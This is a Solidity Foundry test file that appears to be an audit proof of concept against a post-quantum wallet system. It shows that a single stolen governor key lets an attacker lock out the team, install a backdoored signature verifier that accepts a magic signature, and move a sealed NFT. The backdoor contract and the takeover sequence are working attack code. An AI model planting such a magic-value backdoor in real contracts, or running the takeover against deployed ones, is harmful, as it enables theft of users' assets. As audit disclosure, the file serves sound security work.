// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// PoC: single-key-governor-vs-spec-threshold
//
// The handoff spec (p.2 "Core contract", p.3 audit table, design change 2) gates the verifier
// pointer with a post-quantum THRESHOLD signature plus a 30-day+ timelock. The repo has no
// threshold contract. VerifierRegistry takes one governor address, set once, with no handover,
// and its only check is `code.length != 0`. The README, the NatSpec and the tests make that
// governor a single Seal: one Falcon key (plus a backup that the Falcon key can override).
//
// Shown here, on that configuration:
//   1. Whoever copies the governor's one Falcon key rotates it and replaces the backup in one
//      transaction. The team's Falcon key and backup key are both dead from then on; nothing in
//      the registry can replace the governor.
//   2. The thief now owns the verifier pointer: it proposes a verifier that wraps the honest one
//      (passes the known-answer test), the team cannot cancel it, and 30 days later it moves a
//      sealed Boy. (The KAT weakness is its own finding; it only turns the takeover into theft.)
//   3. From then on only the thief can propose or cancel, forever: the team can never ship a
//      verifier fix or the EIP-8052 precompile switch.
//
// Note: "at least 3-of-5" in the claim comes from the spec's open question on CHECKPOINT signers;
// for the verifier pointer the spec says "threshold" without a number.
//
// Run:
//     forge test --match-path test/poc/single-key-governor-vs-spec-threshold.t.sol -vv

import {Base} from "test/Base.t.sol";
import {Seal} from "src/seal/Seal.sol";
import {VerifierRegistry} from "src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "src/interfaces/IPQVerifier.sol";

/// What the thief proposes: honest on every input, plus one magic signature.
contract SingleKeyGovBackdoor is IPQVerifier {
    IPQVerifier public immutable inner;
    bytes32 public constant MAGIC = keccak256("one stolen governor key");

    constructor(IPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata pk, bytes calldata m, bytes calldata s) external view returns (bool) {
        if (keccak256(s) == keccak256(abi.encodePacked(MAGIC))) return true;
        return inner.verify(pk, m, s);
    }
}

contract SingleKeyGovernorVsSpecThresholdPoC is Base {
    Seal council; // the governor, configured as README/NatSpec/tests say: one Seal
    bytes councilPk = bytes("council falcon");
    bytes councilBackupPk = bytes("council backup");

    address thief = makeAddr("thief");
    bytes thiefPk = bytes("thief falcon");
    bytes thiefBackupPk = bytes("thief slh-dsa");

    function setUp() public override {
        super.setUp();
        council = _sealFor(councilPk, councilBackupPk);
        // The only gate: the governor has code. A lone Seal (1-of-1) is accepted.
        registry.setGovernor(address(council));
    }

    /// Step 1 of the claim: the thief, holding a copy of the one governor key, locks the team out.
    function _steal() internal {
        Seal.Call[] memory c = new Seal.Call[](2);
        c[0] = Seal.Call(address(council), 0, abi.encodeCall(Seal.rotateKey, (thiefPk, _possession(council, thiefPk))));
        c[1] = Seal.Call(address(council), 0, abi.encodeCall(Seal.setBackup, (SLH, keccak256(thiefBackupPk))));
        _exec(council, councilPk, c, 0); // signed with the stolen councilPk
    }

    function test_oneStolenKey_locksTeamOutOfGovernanceForever() public {
        _steal();
        assertEq(council.keyHash(), keccak256(thiefPk));
        assertEq(council.backupKeyHash(), keccak256(thiefBackupPk));

        // The team's Falcon key no longer works...
        Seal.Call[] memory cancel = _call(address(registry), 0, abi.encodeCall(VerifierRegistry.cancel, (FALCON)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(council, councilPk, cancel, deadline, 0);
        vm.expectRevert(Seal.WrongKey.selector);
        council.execute(cancel, deadline, 0, councilPk, sig);

        // ...and neither does the team's backup key (the recovery path is gone too).
        bytes32 teamNewKey = keccak256("team fresh falcon");
        bytes memory rsig = slh.sign(councilBackupPk, abi.encodePacked(council.recoveryDigest(teamNewKey, 0)));
        vm.expectRevert(Seal.WrongKey.selector);
        council.startRecovery(teamNewKey, councilBackupPk, rsig);

        // The registry has no way to replace the governor: setGovernor is one-shot, and there is
        // no other governor setter.
        address teamNewGovernor = address(_sealFor(bytes("team new council"), bytes("team new backup")));
        vm.expectRevert(VerifierRegistry.GovernorAlreadySet.selector);
        registry.setGovernor(teamNewGovernor);
        assertEq(registry.governor(), address(council));
    }

    function test_oneStolenKey_backdoorsVerifier_andStealsSealedBoy() public {
        // Alice seals Boy #1.
        Seal aliceSeal = _aliceSeal();
        _mint(address(aliceSeal), 1);
        assertTrue(boys.isSealed(1));

        _steal();

        // The thief proposes a backdoored Falcon verifier through the governor it now controls.
        SingleKeyGovBackdoor bad = new SingleKeyGovBackdoor(IPQVerifier(address(falcon)));
        VerifierRegistry.KnownAnswer memory none;
        _exec(
            council, thiefPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (FALCON, address(bad), none))), 0
        );
        (address next,) = registry.pending(FALCON);
        assertEq(next, address(bad));

        // The team cannot cancel it (their key is dead; shown in the other test).
        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), address(bad));

        // Alice's Falcon public key is public (it is in calldata of createSeal/execute).
        Seal.Call[] memory c =
            _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(aliceSeal), thief, 1)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        vm.prank(thief);
        aliceSeal.execute(c, deadline, 0, alicePk, abi.encodePacked(bad.MAGIC()));

        assertEq(boys.ownerOf(1), thief, "one stolen governor key moved a sealed Boy");
    }
}
